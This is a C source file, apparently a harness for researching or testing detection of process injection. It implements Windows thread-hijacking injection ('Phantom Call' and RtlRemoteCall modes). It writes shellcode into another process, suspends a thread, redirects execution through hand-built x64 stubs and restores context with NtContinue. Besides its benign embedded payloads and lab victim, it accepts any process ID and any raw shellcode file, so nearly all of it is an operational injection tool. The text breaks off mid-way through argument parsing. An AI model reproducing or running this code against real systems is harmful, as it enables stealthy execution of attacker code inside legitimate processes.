/*
 * Technique 5: Phantom Call / RtlRemoteCall
 *
 *   phantom (default):
 *     OpenProcess -> VirtualAllocEx -> WriteProcessMemory
 *       -> (VirtualProtectEx RW -> RX)
 *     OpenThread(THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME)
 *       -> SuspendThread -> GetThreadContext
 *       -> build a crafted remote x64 call frame (16-byte aligned call
 *          boundary RSP, 32-byte shadow space, stack args, safe return)
 *       -> hijack RIP to a remote callsite stub that `call`s the staged
 *          shellcode on the crafted stack, then jumps to a restore stub
 *       -> SetThreadContext -> ResumeThread
 *     The payload returns into the restore stub, which writes a completion
 *     marker and calls ntdll!NtContinue with the saved original CONTEXT.
 *
 *   rtlremotecall:
 *     Stage a buffer holding restore CONTEXT + NtContinue + call target +
 *     args + crafted stack top, stage a callsite stub that unpacks the buffer
 *     using R12 (the RtlRemoteCall PassContext argument register), then invoke
 *     ntdll!RtlRemoteCall(Process, Thread, CallSite, 1, &buffer_ptr, TRUE,
 *     AlreadySuspended=TRUE). RtlRemoteCall sets R12/RSP/RIP in the suspended
 *     thread context; the injector resumes the thread itself and the stub
 *     calls the payload, then NtContinue(&restoreContext, FALSE).
 *
 * Test harness options:
 *   --pid <pid>           inject into an existing process instead of spawning a victim
 *   --payload <name>      embedded payload: print_message (default), create_temp_file, exit_error
 *   --shellcode <file>    inject raw shellcode from a file instead of an embedded payload
 *   --victim-wait <ms>    lifetime of the self-spawned victim process (default 20000)
 *   --timeout <ms>        wait for shellcode completion / verification (default 5000)
 *   --thread-id <tid>     hijack the specified target thread
 *   --victim-mode <mode>  victim mode for --victim or spawned victim: threads|sleep
 *   --mode <mode>         phantom (default) | rtlremotecall
 *   --rtlremotecall       shorthand for --mode rtlremotecall
 *   --rwx                 allocate PAGE_EXECUTE_READWRITE (default: RW -> RX)
 *   --keep-victim         leave a spawned victim running after the test
 *   --victim              internal mode: run victim for --victim-wait and exit
 */

#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>

#include "embedded_shellcodes.h"

#define DEFAULT_VICTIM_WAIT_MS 20000
#define DEFAULT_TIMEOUT_MS      5000
#define REMOTE_STACK_SIZE       0x10000
#define RESTORE_SETTLE_MS       200
#define COMPLETION_MARKER       0x50484E35UL
#define STUB_BLOCK_SIZE         0x1000
#define RESTORE_STUB_OFFSET     0x100

#define RCB_ALIGN16(x) (((x) + 15u) & ~(size_t)15u)

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

#ifndef THREAD_ENTRY_SUSPENDED
#define THREAD_ENTRY_SUSPENDED 0x00000001
#endif

#ifndef THREAD_QUERY_LIMITED_INFORMATION
#define THREAD_QUERY_LIMITED_INFORMATION 0x0800
#endif

#define THREAD_IS_TERMINATED_CLASS 20
#define THREAD_SUSPEND_COUNT_CLASS 35

typedef NTSTATUS (NTAPI *pNtQueryInformationThread)(
    HANDLE ThreadHandle,
    ULONG ThreadInformationClass,
    PVOID ThreadInformation,
    ULONG ThreadInformationLength,
    PULONG ReturnLength);

typedef HRESULT (WINAPI *pSetThreadDescription)(HANDLE hThread, PCWSTR lpThreadDescription);
typedef HRESULT (WINAPI *pGetThreadDescription)(HANDLE hThread, PWSTR *ppszThreadDescription);

typedef NTSTATUS (NTAPI *pRtlRemoteCall)(
    HANDLE Process,
    HANDLE Thread,
    PVOID CallSite,
    ULONG ArgumentCount,
    PULONG_PTR Arguments,
    BOOLEAN PassContext,
    BOOLEAN AlreadySuspended);

typedef enum {
    VICTIM_MODE_THREADS = 0,
    VICTIM_MODE_SLEEP = 1
} VictimMode;

typedef enum {
    HIJACK_MODE_PHANTOM = 0,
    HIJACK_MODE_RTLREMOTECALL = 1
} HijackMode;

typedef struct {
    const char    *name;
    const BYTE    *data;
    DWORD          size;
} Payload;

typedef struct {
    HANDLE handle;
    DWORD  tid;
    WCHAR  desc[64];
} ThreadInfo;

typedef struct {
    ThreadInfo *items;
    int         count;
    int         cap;
} ThreadSet;

static const Payload EMBEDDED_PAYLOADS[] = {
    { "print_message",    embed_print_message,    embed_print_message_len    },
    { "create_temp_file", embed_create_temp_file, embed_create_temp_file_len },
    { "exit_error",       embed_exit_error,       embed_exit_error_len       },
};

static const char *g_prog = "app.exe";
static pNtQueryInformationThread g_pNtQueryInformationThread = NULL;
static pSetThreadDescription g_pSetThreadDescription = NULL;
static pGetThreadDescription g_pGetThreadDescription = NULL;
static pRtlRemoteCall g_pRtlRemoteCall = NULL;

static void usage(void)
{
    fprintf(stderr,
        "usage: %s [--pid PID] [--payload print_message|create_temp_file|exit_error]\n"
        "       %*s [--shellcode FILE] [--victim-wait MS] [--timeout MS]\n"
        "       %*s [--thread-id TID] [--victim-mode threads|sleep]\n"
        "       %*s [--mode phantom|rtlremotecall] [--rtlremotecall] [--rwx]\n"
        "       %*s [--keep-victim]\n"
        "\n"
        "preconditions:\n"
        "  target needs an accessible, non-suspended, non-terminated thread that can\n"
        "  be suspended safely and redirected without deadlocking the process;\n"
        "  requires THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME.\n"
        "  phantom mode calls the payload on an attacker-crafted remote x64 stack\n"
        "  (16-byte aligned call boundary, 32-byte shadow space, safe return to a\n"
        "  restore stub that calls NtContinue); both processes must share ntdll build.\n"
        "  rtlremotecall mode calls ntdll!RtlRemoteCall with PassContext=TRUE and a\n"
        "  weaponized buffer; target must NOT have Control Flow Guard enforced\n"
        "  (RtlRemoteCall fails with STATUS_NOT_SUPPORTED on CFG-enforced targets).\n"
        "lab victim (test harness only, not a generic real target):\n"
        "  --victim-mode threads creates extra idle worker thread(s) named\n"
        "    procinj-hijack-worker to suspend/hijack (default);\n"
        "  --victim-mode sleep just sleeps the main thread.\n"
        "real target selection:\n"
        "  --pid PID [--thread-id TID]; without --thread-id the injector skips\n"
        "  terminated/suspended threads and picks the first usable candidate, but\n"
        "  safety of an arbitrary thread cannot be proven remotely. Use --thread-id\n"
        "  for a known idle/waiting thread; verifiable payloads fail on --timeout\n"
        "  if the hijack target cannot execute the payload.\n"
        "cleanup:\n"
        "  the payload returns to a remote restore path that calls NtContinue with\n"
        "  the saved original CONTEXT, so the hijacked thread resumes where it left\n"
        "  off. Remote buffers are freed after a completion marker is observed.\n",
        g_prog, (int)strlen(g_prog), "",
        (int)strlen(g_prog), "",
        (int)strlen(g_prog), "",
        (int)strlen(g_prog), "");
}

static void wide_to_narrow(const WCHAR *w, char *out, size_t out_size)
{
    if (!w || !out || out_size == 0) {
        return;
    }
    if (WideCharToMultiByte(CP_ACP, 0, w, -1, out, (int)out_size, NULL, NULL) == 0) {
        out[0] = '\0';
    }
    out[out_size - 1] = '\0';
}

static void load_dynamic_apis(void)
{
    HMODULE h_ntdll = GetModuleHandleW(L"ntdll.dll");
    HMODULE h_k32   = GetModuleHandleW(L"kernel32.dll");

    if (h_ntdll) {
        g_pNtQueryInformationThread =
            (pNtQueryInformationThread)(void *)GetProcAddress(h_ntdll, "NtQueryInformationThread");
        g_pRtlRemoteCall =
            (pRtlRemoteCall)(void *)GetProcAddress(h_ntdll, "RtlRemoteCall");
    }
    if (h_k32) {
        g_pSetThreadDescription =
            (pSetThreadDescription)(void *)GetProcAddress(h_k32, "SetThreadDescription");
        g_pGetThreadDescription =
            (pGetThreadDescription)(void *)GetProcAddress(h_k32, "GetThreadDescription");
    }
}

/* Duplicate a standard handle so it can be inherited by the victim process.
 * This lets injected shellcode that writes to STD_OUTPUT_HANDLE appear in our
 * own captured stdout. */
static HANDLE duplicate_inheritable(HANDLE h)
{
    HANDLE dup = NULL;
    if (h == NULL || h == INVALID_HANDLE_VALUE) {
        return NULL;
    }
    if (!DuplicateHandle(GetCurrentProcess(), h, GetCurrentProcess(),
                         &dup, 0, TRUE, DUPLICATE_SAME_ACCESS)) {
        return NULL;
    }
    return dup;
}

static const WCHAR *victim_mode_name(VictimMode mode)
{
    return mode == VICTIM_MODE_SLEEP ? L"sleep" : L"threads";
}

static BOOL spawn_victim(DWORD wait_ms, VictimMode victim_mode, PROCESS_INFORMATION *pi)
{
    WCHAR exe[MAX_PATH];
    WCHAR cmdline[MAX_PATH + 192];
    STARTUPINFOW si;
    HANDLE h_in  = NULL;
    HANDLE h_out = NULL;
    HANDLE h_err = NULL;
    BOOL use_std = FALSE;
    BOOL ok;

    if (GetModuleFileNameW(NULL, exe, MAX_PATH) == 0) {
        fprintf(stderr, "[-] GetModuleFileNameW failed (error %lu)\n", GetLastError());
        return FALSE;
    }

    swprintf(cmdline, sizeof(cmdline) / sizeof(cmdline[0]),
             L"\"%ls\" --victim --victim-wait %lu --victim-mode %ls",
             exe, (unsigned long)wait_ms, victim_mode_name(victim_mode));

    h_in  = duplicate_inheritable(GetStdHandle(STD_INPUT_HANDLE));
    h_out = duplicate_inheritable(GetStdHandle(STD_OUTPUT_HANDLE));
    h_err = duplicate_inheritable(GetStdHandle(STD_ERROR_HANDLE));
    if (h_in != NULL && h_out != NULL && h_err != NULL) {
        use_std = TRUE;
    }

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    if (use_std) {
        si.dwFlags    = STARTF_USESTDHANDLES;
        si.hStdInput  = h_in;
        si.hStdOutput = h_out;
        si.hStdError  = h_err;
    }

    ZeroMemory(pi, sizeof(*pi));
    ok = CreateProcessW(exe, cmdline, NULL, NULL, TRUE, 0, NULL, NULL, &si, pi);
    if (!ok) {
        fprintf(stderr, "[-] CreateProcessW failed (error %lu)\n", GetLastError());
    }

    if (h_in)  CloseHandle(h_in);
    if (h_out) CloseHandle(h_out);
    if (h_err) CloseHandle(h_err);

    return ok;
}

static DWORD WINAPI victim_worker_proc(LPVOID param)
{
    (void)param;
    /* Idle loop: always suspendable, never exits on its own, and resumes
     * normally after the hijacked context is restored. */
    for (;;) {
        Sleep(50);
    }
    return 0;
}

static int run_victim(DWORD wait_ms, VictimMode mode)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)wait_ms;
    HANDLE h_worker = NULL;

    if (mode == VICTIM_MODE_THREADS) {
        DWORD worker_tid = 0;
        h_worker = CreateThread(NULL, 0, victim_worker_proc, NULL, 0, &worker_tid);
        if (h_worker && g_pSetThreadDescription) {
            g_pSetThreadDescription(h_worker, L"procinj-hijack-worker");
        }
    }

    /* Keep the main thread alive in slices so the process lifetime matches
     * --victim-wait without preventing process exit. */
    for (;;) {
        ULONGLONG now = GetTickCount64();
        ULONGLONG left;
        DWORD slice;
        if (now >= deadline) {
            break;
        }
        left = deadline - now;
        slice = left > 50 ? 50 : (DWORD)left;
        Sleep(slice);
    }

    if (h_worker) {
        CloseHandle(h_worker);
    }
    return 0;
}

static BYTE *read_file(const char *path, DWORD *size_out)
{
    FILE *f;
    long len;
    BYTE *buf;

    f = fopen(path, "rb");
    if (!f) {
        fprintf(stderr, "[-] cannot open shellcode file '%s'\n", path);
        return NULL;
    }
    if (fseek(f, 0, SEEK_END) != 0) {
        fclose(f);
        fprintf(stderr, "[-] fseek failed on '%s'\n", path);
        return NULL;
    }
    len = ftell(f);
    if (len <= 0) {
        fclose(f);
        fprintf(stderr, "[-] shellcode file '%s' is empty or unreadable\n", path);
        return NULL;
    }
    rewind(f);
    buf = (BYTE *)malloc((size_t)len);
    if (!buf) {
        fclose(f);
        fprintf(stderr, "[-] out of memory reading '%s'\n", path);
        return NULL;
    }
    if (fread(buf, 1, (size_t)len, f) != (size_t)len) {
        fclose(f);
        free(buf);
        fprintf(stderr, "[-] short read on '%s'\n", path);
        return NULL;
    }
    fclose(f);
    *size_out = (DWORD)len;
    return buf;
}

static void free_thread_set(ThreadSet *ts)
{
    int i;
    for (i = 0; i < ts->count; i++) {
        if (ts->items[i].handle) {
            CloseHandle(ts->items[i].handle);
        }
    }
    free(ts->items);
    ZeroMemory(ts, sizeof(*ts));
}

static BOOL query_thread_ulong(HANDLE h_thread, ULONG info_class, ULONG *value_out)
{
    ULONG value = 0;
    NTSTATUS status;

    if (!g_pNtQueryInformationThread) {
        return FALSE;
    }
    status = g_pNtQueryInformationThread(h_thread, info_class,
                                         &value, sizeof(value), NULL);
    if (!NT_SUCCESS(status)) {
        return FALSE;
    }
    *value_out = value;
    return TRUE;
}

static BOOL add_thread(ThreadSet *ts, DWORD tid, int report_errors)
{
    HANDLE h;
    ThreadInfo *new_items;
    ULONG terminated = 0;
    ULONG suspend_count = 0;
    WCHAR desc[64];

    /* Hijacking needs context get/set and suspend/resume. Ask for query
     * rights too so we can validate thread state and read descriptions, but
     * fall back to the minimal right set if needed. */
    h = OpenThread(THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME |
                   THREAD_QUERY_INFORMATION | THREAD_QUERY_LIMITED_INFORMATION,
                   FALSE, tid);
    if (!h) {
        h = OpenThread(THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME,
                       FALSE, tid);
    }
    if (!h) {
        if (report_errors) {
            fprintf(stderr, "[-] OpenThread(%lu) failed (error %lu; needs "
                            "THREAD_GET_CONTEXT|THREAD_SET_CONTEXT|THREAD_SUSPEND_RESUME)\n",
                    (unsigned long)tid, GetLastError());
        }
        return FALSE;
    }

    if (query_thread_ulong(h, THREAD_IS_TERMINATED_CLASS, &terminated) &&
        terminated != 0) {
        if (report_errors) {
            fprintf(stderr, "[-] thread %lu is terminated\n", (unsigned long)tid);
        }
        CloseHandle(h);
        return FALSE;
    }
    if (query_thread_ulong(h, THREAD_SUSPEND_COUNT_CLASS, &suspend_count) &&
        suspend_count != 0) {
        if (report_errors) {
            fprintf(stderr, "[-] thread %lu is already suspended (suspend count %lu)\n",
                    (unsigned long)tid, (unsigned long)suspend_count);
        }
        CloseHandle(h);
        return FALSE;
    }

    ZeroMemory(desc, sizeof(desc));
    if (g_pGetThreadDescription) {
        PWSTR pdesc = NULL;
        if (SUCCEEDED(g_pGetThreadDescription(h, &pdesc)) && pdesc) {
            wcsncpy(desc, pdesc, sizeof(desc) / sizeof(desc[0]) - 1);
            desc[sizeof(desc) / sizeof(desc[0]) - 1] = L'\0';
            LocalFree(pdesc);
        }
    }

    if (ts->count == ts->cap) {
        int new_cap = ts->cap == 0 ? 8 : ts->cap * 2;
        new_items = (ThreadInfo *)realloc(ts->items,
                                          (size_t)new_cap * sizeof(ThreadInfo));
        if (!new_items) {
            CloseHandle(h);
            return FALSE;
        }
        ts->items = new_items;
        ts->cap = new_cap;
    }

    ZeroMemory(&ts->items[ts->count], sizeof(ts->items[ts->count]));
    ts->items[ts->count].handle = h;
    ts->items[ts->count].tid = tid;
    memcpy(ts->items[ts->count].desc, desc, sizeof(desc));
    ts->count++;
    return TRUE;
}

static int collect_process_threads(DWORD pid, ThreadSet *ts)
{
    HANDLE snap;
    THREADENTRY32 te;
    BOOL more;

    snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[-] CreateToolhelp32Snapshot failed (error %lu)\n", GetLastError());
        return 0;
    }

    ZeroMemory(&te, sizeof(te));
    te.dwSize = sizeof(te);
    more = Thread32First(snap, &te);
    while (more) {
        if (te.th32OwnerProcessID == pid && !(te.dwFlags & THREAD_ENTRY_SUSPENDED)) {
            add_thread(ts, te.th32ThreadID, 0);
        }
        more = Thread32Next(snap, &te);
    }
    CloseHandle(snap);
    return ts->count;
}

static void print_thread_info(const ThreadInfo *ti)
{
    char desc_ascii[128];
    wide_to_narrow(ti->desc, desc_ascii, sizeof(desc_ascii));
    if (desc_ascii[0] != '\0') {
        printf("tid=%lu desc=\"%s\"", (unsigned long)ti->tid, desc_ascii);
    } else {
        printf("tid=%lu", (unsigned long)ti->tid);
    }
}

static BOOL resolve_remote_ntdll_export(DWORD pid, const char *export_name,
                                        ULONGLONG *remote_addr_out)
{
    HANDLE snap;
    MODULEENTRY32W me;
    BOOL more;
    ULONGLONG remote_base = 0;
    HMODULE local_base;
    FARPROC local_proc;
    ULONG_PTR offset;

    local_base = GetModuleHandleW(L"ntdll.dll");
    if (!local_base) {
        fprintf(stderr, "[-] local ntdll.dll not found\n");
        return FALSE;
    }
    local_proc = GetProcAddress(local_base, export_name);
    if (!local_proc) {
        fprintf(stderr, "[-] local ntdll!%s not found\n", export_name);
        return FALSE;
    }
    offset = (ULONG_PTR)local_proc - (ULONG_PTR)local_base;

    snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[-] module snapshot for pid %lu failed (error %lu)\n",
                (unsigned long)pid, GetLastError());
        return FALSE;
    }

    ZeroMemory(&me, sizeof(me));
    me.dwSize = sizeof(me);
    more = Module32FirstW(snap, &me);
    while (more) {
        if (_wcsicmp(me.szModule, L"ntdll.dll") == 0) {
            remote_base = (ULONGLONG)(ULONG_PTR)me.modBaseAddr;
            break;
        }
        more = Module32NextW(snap, &me);
    }
    CloseHandle(snap);

    if (remote_base == 0) {
        fprintf(stderr, "[-] ntdll.dll not found in target pid %lu module list\n",
                (unsigned long)pid);
        return FALSE;
    }

    *remote_addr_out = remote_base + (ULONGLONG)offset;
    printf("[+] remote ntdll!%s: target ntdll=0x%p local=0x%p offset=0x%lx -> 0x%p\n",
           export_name, (void *)(ULONG_PTR)remote_base, (void *)local_base,
           (unsigned long)offset, (void *)(ULONG_PTR)*remote_addr_out);
    return TRUE;
}

static void emit_bytes(BYTE *buf, size_t *off, const BYTE *bytes, size_t n)
{
    memcpy(buf + *off, bytes, n);
    *off += n;
}

static void emit_u32le(BYTE *buf, size_t *off, DWORD v)
{
    buf[(*off)++] = (BYTE)(v & 0xFF);
    buf[(*off)++] = (BYTE)((v >> 8) & 0xFF);
    buf[(*off)++] = (BYTE)((v >> 16) & 0xFF);
    buf[(*off)++] = (BYTE)((v >> 24) & 0xFF);
}

static void emit_u64le(BYTE *buf, size_t *off, ULONGLONG v)
{
    int i;
    for (i = 0; i < 8; i++) {
        buf[(*off)++] = (BYTE)((v >> (i * 8)) & 0xFF);
    }
}

/* Build the x64 restore stub.  It is entered via `ret` from the shellcode, so
 * at entry RSP is 16-byte aligned (shellcode entry RSP % 16 == 8 plus the 8
 * byte return address pop).  The stub:
 *   sub rsp, 0x20                    ; shadow space, keep 16-byte alignment
 *   mov rax, marker_addr
 *   mov dword ptr [rax], MARKER
 *   mov rcx, context_addr            ; CONTEXT* arg for NtContinue
 *   xor edx, edx                     ; TestAlert = FALSE
 *   mov rax, NtContinue_addr
 *   call rax
 *   ud2                              ; unreachable if NtContinue succeeds
 */
static size_t build_restore_stub(BYTE *stub, ULONG_PTR marker_addr,
                                 ULONG_PTR ctx_addr, ULONGLONG ntcontinue_addr)
{
    static const BYTE sub_rsp_20[] = { 0x48, 0x83, 0xEC, 0x20 };
    static const BYTE mov_rax[]    = { 0x48, 0xB8 };
    static const BYTE mov_dword_rax[] = { 0xC7, 0x00 };
    static const BYTE mov_rcx[]    = { 0x48, 0xB9 };
    static const BYTE xor_edx[]    = { 0x31, 0xD2 };
    static const BYTE call_rax[]   = { 0xFF, 0xD0 };
    static const BYTE ud2[]        = { 0x0F, 0x0B };
    size_t off = 0;

    emit_bytes(stub, &off, sub_rsp_20, sizeof(sub_rsp_20));
    emit_bytes(stub, &off, mov_rax, sizeof(mov_rax));
    emit_u64le(stub, &off, (ULONGLONG)marker_addr);
    emit_bytes(stub, &off, mov_dword_rax, sizeof(mov_dword_rax));
    emit_u32le(stub, &off, COMPLETION_MARKER);
    emit_bytes(stub, &off, mov_rcx, sizeof(mov_rcx));
    emit_u64le(stub, &off, (ULONGLONG)ctx_addr);
    emit_bytes(stub, &off, xor_edx, sizeof(xor_edx));
    emit_bytes(stub, &off, mov_rax, sizeof(mov_rax));
    emit_u64le(stub, &off, ntcontinue_addr);
    emit_bytes(stub, &off, call_rax, sizeof(call_rax));
    emit_bytes(stub, &off, ud2, sizeof(ud2));
    return off;
}

/* Phantom Call callsite stub.  Entered via SetThreadContext with RSP pointing
 * at the 16-byte-aligned call boundary of the crafted remote stack and
 * RCX/RDX/R8/R9 carrying the first four arguments.  It executes a real x64
 * `call` to the payload (pushing a return address and giving the payload the
 * normal RSP % 16 == 8 entry alignment, 32-byte shadow space and stack args),
 * then jumps to the restore stub with RSP back at the 16-byte-aligned call
 * boundary.  The restore stub completes via NtContinue. */
static size_t build_phantom_callsite(BYTE *stub, ULONG_PTR func_addr,
                                     ULONG_PTR restore_addr)
{
    static const BYTE mov_rax[]  = { 0x48, 0xB8 }; /* mov rax, imm64 */
    static const BYTE call_rax[] = { 0xFF, 0xD0 }; /* call rax */
    static const BYTE jmp_rax[]  = { 0xFF, 0xE0 }; /* jmp rax */
    size_t off = 0;

    emit_bytes(stub, &off, mov_rax, sizeof(mov_rax));
    emit_u64le(stub, &off, (ULONGLONG)func_addr);
    emit_bytes(stub, &off, call_rax, sizeof(call_rax));
    emit_bytes(stub, &off, mov_rax, sizeof(mov_rax));
    emit_u64le(stub, &off, (ULONGLONG)restore_addr);
    emit_bytes(stub, &off, jmp_rax, sizeof(jmp_rax));
    return off;
}

/* Emit `mov reg, [r12 + disp32]`.  base is the ModRM reg field (0=rax,
 * 1=rcx, 2=rdx, 4=rsp, 8=r8, 9=r9); rex_r adds the REX.R bit for r8-r15. */
static void emit_mov_from_r12(BYTE *buf, size_t *off, int reg_field,
                              int rex_r, size_t disp)
{
    BYTE rex = (BYTE)(0x49 | (rex_r ? 0x04 : 0x00)); /* REX.W | REX.B (+ R) */
    BYTE modrm = (BYTE)(0x84 | ((reg_field & 7) << 3)); /* mod=10, rm=SIB */
    static const BYTE sib = 0x24; /* index=none, base=r12 */

    buf[(*off)++] = rex;
    buf[(*off)++] = 0x8B;
    buf[(*off)++] = modrm;
    buf[(*off)++] = sib;
    emit_u32le(buf, off, (DWORD)disp);
}

/* RtlRemoteCall weaponized callsite stub.  RtlRemoteCall with PassContext=TRUE
 * and ArgumentCount=1 places our buffer pointer in R12 when the thread starts
 * here.  The stub switches to the crafted remote stack, loads the target
 * function and four register args from the buffer, calls the payload, then
 * reloads the buffer address independently and calls NtContinue on the saved
 * restore CONTEXT at buffer offset 0. */
static size_t build_rtlremotecall_callsite(BYTE *stub,
                                           ULONG_PTR remote_buf_addr,
                                           ULONG_PTR marker_addr,
                                           size_t stack_off,
                                           size_t arg1_off, size_t arg2_off,
                                           size_t arg3_off, size_t arg4_off,
                                           size_t func_off, size_t ntcont_off)
{
    static const BYTE call_rax[] = { 0xFF, 0xD0 };
    static const BYTE mov_rax_imm64[] = { 0x48, 0xB8 }; /* mov rax, imm64 */
    static const BYTE mov_dword_rax[] = { 0xC7, 0x00 }; /* mov dword [rax], imm32 */
    static const BYTE mov_r12_imm64[] = { 0x49, 0xBC }; /* mov r12, imm64 */
    static const BYTE mov_rcx_r12[] = { 0x4C, 0x89, 0xE1 };
    static const BYTE xor_edx[] = { 0x31, 0xD2 };
    static const BYTE ud2[] = { 0x0F, 0x0B };
    size_t off = 0;

    emit_mov_from_r12(stub, &off, 4, 0, stack_off);  /* mov rsp,[r12+stack] */
    emit_mov_from_r12(stub, &off, 1, 0, arg1_off);   /* mov rcx,[r12+arg1] */
    emit_mov_from_r12(stub, &off, 2, 0, arg2_off);   /* mov rdx,[r12+arg2] */
    emit_mov_from_r12(stub, &off, 0, 1, arg3_off);   /* mov r8, [r12+arg3] */
    emit_mov_from_r12(stub, &off, 1, 1, arg4_off);   /* mov r9, [r12+arg4] */
    emit_mov_from_r12(stub, &off, 0, 0, func_off);   /* mov rax,[r12+func] */
    emit_bytes(stub, &off, call_rax, sizeof(call_rax));

    /* Reload the buffer address independently of the payload's register use,
     * write the completion marker, then restore via NtContinue. */
    emit_bytes(stub, &off, mov_r12_imm64, sizeof(mov_r12_imm64));
    emit_u64le(stub, &off, (ULONGLONG)remote_buf_addr);
    emit_bytes(stub, &off, mov_rax_imm64, sizeof(mov_rax_imm64));
    emit_u64le(stub, &off, (ULONGLONG)marker_addr);
    emit_bytes(stub, &off, mov_dword_rax, sizeof(mov_dword_rax));
    emit_u32le(stub, &off, COMPLETION_MARKER);
    emit_bytes(stub, &off, mov_rcx_r12, sizeof(mov_rcx_r12));
    emit_bytes(stub, &off, xor_edx, sizeof(xor_edx));
    emit_mov_from_r12(stub, &off, 0, 0, ntcont_off); /* mov rax,[r12+ntcont] */
    emit_bytes(stub, &off, call_rax, sizeof(call_rax));
    emit_bytes(stub, &off, ud2, sizeof(ud2));
    return off;
}

static void put_u64le(BYTE *buf, size_t off, ULONGLONG v)
{
    int i;
    for (i = 0; i < 8; i++) {
        buf[off + (size_t)i] = (BYTE)((v >> (i * 8)) & 0xFF);
    }
}

static BOOL build_temp_file_path(WCHAR *path, size_t cch, DWORD pid)
{
    WCHAR temp_dir[MAX_PATH + 1];
    DWORD n = GetTempPathW(MAX_PATH, temp_dir);
    if (n == 0 || n >= MAX_PATH) {
        return FALSE;
    }
    swprintf(path, cch, L"%ls%lu.txt", temp_dir, (unsigned long)pid);
    return TRUE;
}

static BOOL wait_for_completion_marker(HANDLE h_proc, LPVOID remote_marker,
                                       DWORD timeout_ms, int *process_exited_out)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)timeout_ms;

    for (;;) {
        DWORD marker = 0;
        SIZE_T rd = 0;
        if (ReadProcessMemory(h_proc, remote_marker, &marker, sizeof(marker), &rd) &&
            rd == sizeof(marker) && marker == COMPLETION_MARKER) {
            return TRUE;
        }
        if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
            *process_exited_out = 1;
            return FALSE;
        }
        if (GetTickCount64() >= deadline) {
            return FALSE;
        }
        Sleep(20);
    }
}
int main(int argc, char **argv)
{
    DWORD target_pid    = 0;
    DWORD target_tid    = 0;
    DWORD victim_wait   = DEFAULT_VICTIM_WAIT_MS;
    DWORD timeout_ms    = DEFAULT_TIMEOUT_MS;
    const char *payload_name = "print_message";
    const char *shellcode_path = NULL;
    int use_rwx = 0;
    int keep_victim = 0;
    int victim_mode_arg = 0;
    VictimMode victim_mode = VICTIM_MODE_THREADS;
    HijackMode hijack_mode = HIJACK_MODE_PHANTOM;

    const BYTE *sc = NULL;
    DWORD sc_size = 0;
    const char *sc_source = NULL;
    int sc_owned = 0;
    const char *result_check = NULL;

    PROCESS_INFORMATION pi;
    BOOL spawned = FALSE;

    HANDLE h_proc = NULL;
    LPVOID remote_sc = NULL;
    LPVOID remote_ctx = NULL;
    LPVOID remote_callbuf = NULL;
    LPVOID remote_marker = NULL;
    LPVOID remote_stack = NULL;
    LPVOID remote_stub = NULL;
    SIZE_T written = 0;
    DWORD old_protect = 0;

    ThreadSet threads;
    ThreadInfo *target = NULL;
    HANDLE h_thread = NULL;
    DWORD target_thread_id = 0;
    ULONGLONG remote_ntcontinue = 0;

    CONTEXT orig_ctx;
    CONTEXT hijack_ctx;
    int orig_valid = 0;
    int suspended = 0;
    int resumed = 0;
    int safe_to_free = 0;
    int process_exited = 0;
    DWORD process_code = 0;

    DWORD prev_suspend = 0;
    DWORD prev_resume = 0;
    DWORD wait_res = 0;
    int rc = 1;
    int i;

    ULONGLONG stack_top = 0;
    ULONGLONG call_rsp = 0;
    ULONGLONG callee_rsp = 0;

    /* RtlRemoteCall weaponized buffer layout (all offsets 8-byte aligned). */
    const size_t rcb_ctx_off    = 0;
    const size_t rcb_ntcont_off = RCB_ALIGN16(sizeof(CONTEXT));
    const size_t rcb_func_off   = rcb_ntcont_off + 8;
    const size_t rcb_stack_off  = rcb_func_off + 8;
    const size_t rcb_arg1_off   = rcb_stack_off + 8;
    const size_t rcb_arg2_off   = rcb_arg1_off + 8;
    const size_t rcb_arg3_off   = rcb_arg2_off + 8;
    const size_t rcb_arg4_off   = rcb_arg3_off + 8;
    const size_t rcb_arg5_off   = rcb_arg4_off + 8;
    const size_t rcb_arg6_off   = rcb_arg5_off + 8;
    const size_t rcb_marker_off = rcb_arg6_off + 8;
    const size_t rcb_size       = rcb_marker_off + 8;

    ZeroMemory(&pi, sizeof(pi));
    ZeroMemory(&threads, sizeof(threads));
    ZeroMemory(&orig_ctx, sizeof(orig_ctx));
    ZeroMemory(&hijack_ctx, sizeof(hijack_ctx));

    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--victim") == 0) {
            victim_mode_arg = 1;
        } else if (strcmp(argv[i], "--victim-wait") == 0 && i + 1 < argc) {
            victim_wait = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--victim-mode") == 0 && i + 1 < argc) {
            const char *m = argv[++i];
            if (strcmp(m, "threads") == 0) {
                victim_mode = VICTIM_MODE_THREADS;
            } else if (strcmp(m, "sleep") == 0) {
                victim_mode = VICTIM_MODE_SLEEP;
            } else {
                fprintf(stderr, "[-] unknown victim mode '%s' (try threads, sleep)\n", m);
                return 2;
            }
        } else if (strcmp(argv[i], "--mode") == 0 && i + 1 < argc) {
            const char *m = argv[++i];
            if (strcmp(m, "phantom") == 0) {
                hijack_mode = HIJACK_MODE_PHANTOM;
            } else if (strcmp(m, "rtlremotecall") == 0) {
                hijack_mode = HIJACK_MODE_RTLREMOTECALL;
            } else {
                fprintf(stderr, "[-] unknown mode '%s' (try phantom, rtlremotecall)\n", m);
                return 2;
            }
        } else if (strcmp(argv[i], "--rtlremotecall") == 0) {
            hijack_mode = HIJACK_MODE_RTLREMOTECALL;
        } else if (strcmp(argv[i], "--pid") == 0 && i + 1 < argc) {
            target_pid = (DWORD)strtoul(argv[++i], NULL, 0);
